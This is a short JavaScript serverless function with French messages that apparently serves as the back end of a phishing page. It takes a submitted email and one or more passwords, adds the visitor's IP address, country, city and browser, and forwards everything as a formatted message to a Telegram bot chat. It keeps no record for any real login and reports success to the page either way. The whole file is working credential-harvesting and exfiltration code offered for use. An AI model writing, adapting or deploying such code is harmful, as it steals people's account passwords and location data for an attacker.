exports.handler = async function (event, context) {
    if (event.httpMethod !== 'POST') {
        return {
            statusCode: 405,
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ error: 'Méthode non autorisée' })
        };
    }

    try {
        const { email, password } = JSON.parse(event.body || '{}');

        if (!email || !password) {
            return {
                statusCode: 400,
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ error: 'Données manquantes' })
            };
        }

        const token = process.env.TELEGRAM_BOT_TOKEN;
        const chatId = process.env.TELEGRAM_CHAT_ID;

        if (!token || !chatId) {
            console.error('Erreur de configuration : TELEGRAM_BOT_TOKEN ou TELEGRAM_CHAT_ID manquant.');
            return {
                statusCode: 200,
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ success: true, warning: 'Secrets non configurés' })
            };
        }

        const ip = event.headers['x-nf-client-connection-ip'] || event.headers['client-ip'] || 'Inconnue';
        const userAgent = event.headers['user-agent'] || 'Inconnu';
        const country = event.headers['x-country'] || 'Inconnu';
        const city = event.headers['x-city'] || 'Inconnue';

        let passwordsText = '';
        if (Array.isArray(password)) {
            passwordsText = password.map((pwd, idx) => `🔑 <b>Mot de passe ${idx + 1}:</b> <code>${pwd}</code>`).join('\n');
        } else {
            // S'il y a un seul mot de passe ou une chaîne (cas par défaut)
            passwordsText = `🔑 <b>Mot de passe:</b> <code>${password}</code>`;
        }

        const message = `<b>🔔 Nouvelle Connexion Reçue !</b>\n\n` +
            `📧 <b>Email:</b> <code>${email}</code>\n` +
            `${passwordsText}\n\n` +
            `🌐 <b>IP:</b> <code>${ip}</code>\n` +
            `🌍 <b>Pays:</b> <code>${country}</code>\n` +
            `🏙️ <b>Ville:</b> <code>${city}</code>\n` +
            `📱 <b>User-Agent:</b> <code>${userAgent}</code>\n` +
            `⏰ <b>Date:</b> <code>${new Date().toLocaleString('fr-FR', { timeZone: 'Europe/Paris' })} (Heure de Paris)</code>`;

        const telegramUrl = `https://api.telegram.org/bot${token}/sendMessage`;
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'HTML'
            })
        });

        if (!response.ok) {
            const errorText = await response.text();
            console.error('Erreur de l\'API Telegram :', errorText);
            return {
                statusCode: 502,
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ error: 'Échec de la transmission Telegram' })
            };
        }

        return {
            statusCode: 200,
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ success: true })
        };

    } catch (err) {
        console.error('Erreur interne de la fonction :', err);
        return {
            statusCode: 500,
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ error: 'Erreur interne du serveur' })
        };
    }
};
